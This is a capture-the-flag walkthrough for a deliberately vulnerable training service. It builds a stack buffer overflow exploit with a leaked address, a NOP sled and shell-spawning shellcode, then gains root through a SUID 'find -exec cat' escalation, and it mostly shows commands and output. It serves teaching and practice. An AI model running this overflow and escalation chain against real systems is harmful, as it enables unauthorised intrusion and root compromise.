# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the Docker image via
`docker build -f docker/Dockerfile .`, running it with a test
`CTF_SECRET`, and solving each flag against that live container. No
flag below was read off disk as a shortcut -- each was obtained via
the technique described, and the exact output shown here is what the
service actually sent back.

## Before you start

Build and run the box:

```
docker build -t coreburnd-noob -f docker/Dockerfile .
docker run -d --rm -e CTF_SECRET=<your-secret> -p 7601:7601 -p 7701:7701 coreburnd-noob
```

Port 7601 is `coreburnd` itself (a raw TCP protocol: `HELP`, `LEAK`,
`ECHO <len>\n<len raw bytes>`). Port 7701 serves the exact compiled
binary the service is running, over plain HTTP, for offline analysis.

## Flag 1 -- recon

Just connect. The banner hands this one over for free, along with the
one fact that matters for everything else: no canary, no PIE, no NX.

```
$ nc 127.0.0.1 7601
=== FENWICK SYSTEMS coreburnd (noob/shellcode build) ===
Recon flag: HLC{72151737e3}
No canary/PIE/NX on this build. Challenge binary: GET /coreburnd on the file port.
Commands: HELP, LEAK, ECHO <len>\n<len raw bytes>
```

## Flag 2 -- embedded build tag

Download the binary from the file port and grep its strings -- the
build process patches a per-deployment flag directly into the
compiled binary at a fixed-size placeholder, readable without ever
touching the running service:

```
$ curl -s -o coreburnd http://127.0.0.1:7701/coreburnd
$ strings coreburnd | grep HLC
DBG_BUILD=HLC{aed0cb3202}
```

## Flag 3 -- RIP control checkpoint

`ECHO` copies attacker-controlled bytes into a fixed 64-byte stack
buffer (`vuln_echo`'s `name[64]`) with no bounds check and no canary
to catch it. The return address sits 72 bytes past the start of that
buffer (confirmed by the server's own SIGSEGV handler dumping the
faulting RIP), so overwriting those 72 bytes of padding plus the next
8 with a recognizable value proves exact RIP control before worrying
about a real payload:

```
$ payload = b"A"*72 + (0x0000414141414141).to_bytes(8, "little")
$ send: ECHO 80\n<payload>

echo: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
CHECKPOINT: RIP control confirmed. Flag 3: HLC{0b27046848}
```

The server's crash handler recognizes `RIP == 0x0000414141414141`
specifically and hands back the flag the instant it fires -- you don't
need a working shellcode jump yet, just proof you can redirect
execution to an exact address.

## Flag 4 through Flag 10 -- real shellcode, full root chain

With no PIE, the real exploit needs one more piece: a live stack
address to jump to, since ASLR still randomizes the stack itself even
with PIE off. `LEAK` hands back the address of a sibling 64-byte stack
buffer in the same function-call frame:

```
$ send: LEAK\n
BUF_ADDR:0x7fffc85bf570
```

`leak_addr()`'s own buffer sits at a fixed, empirically-measured +0x10
offset below `vuln_echo`'s real buffer (both are called at the same
stack depth from `handle_client`, so the relationship is stable across
connections even though ASLR moves the absolute address every time).
From there the real payload is: 72 bytes of padding, a return address
pointing just past the saved-return-address slot (where a NOP sled and
the actual shellcode live), the sled, then a small hand-written amd64
shellcode that opens `/bin/sh` on fds 0/1/2 and `execve`s it:

```python
leaked = 0x7fffc85bf570          # from LEAK on this connection
addr = leaked + 0x10             # real vuln_echo buffer
target = addr + 72 + 8           # just past the return-address slot
payload = b"A"*72 + target.to_bytes(8, "little") + b"\x90"*16 + SHELLCODE
# send: ECHO <len(payload)>\n<payload>
```

This lands a shell running as `svc_coreburn`, the account the service
itself runs as:

```
$ id
uid=1000(svc_coreburn) gid=1000(svc_coreburn) groups=1000(svc_coreburn)

$ cat /opt/run/exploit_confirmed.txt
HLC{03d00c9071}                                                  # Flag 4

$ cat /home/svc_coreburn/user.txt
HLC{c17316c582}                                                  # Flag 5

$ cat /home/svc_coreburn/notes.txt
Fenwick field-logging box, decommission list item #4:

- coreburnd itself still ships with every mitigation off. Known issue,
  ticket open since 2019.
- Ops left 'find' SUID root on this unit years ago for a log-rotation
  script that's since been retired. Never got cleaned up.

Flag 6: HLC{dd201978db}                                           # Flag 6
```

The notes file is the hint for the rest: `/usr/bin/find` is SUID root.
Finding it is a checkpoint in its own right (flag 7), and actually
using it to read a root-owned file is the real escalation (flag 8):

```
$ find /root -name .suid_find_token -exec cat {} \;
Flag 7 (you found the SUID bit on /usr/bin/find -- now use it): HLC{e58417602f}

$ find /root -name escalated.txt -exec cat {} \;
Flag 8: HLC{104e721151}

$ find /root -name audit_notes.txt -exec cat {} \;
Fenwick Systems coreburnd audit, unit 1 of 8. Every mitigation this
binary was ever supposed to ship with is still off. Someone will fix
this before it reaches the field. Someone always says that.

Flag 9: HLC{515615c9c7}

$ find /root -name root.txt -exec cat {} \;
HLC{a318df85e5}                                                   # Flag 10
```

`find`'s SUID bit lets any process invoking it read files it otherwise
couldn't -- a classic GTFOBins privesc, and the intended way this
lowest tier hands over root without needing a second memory-corruption
bug.
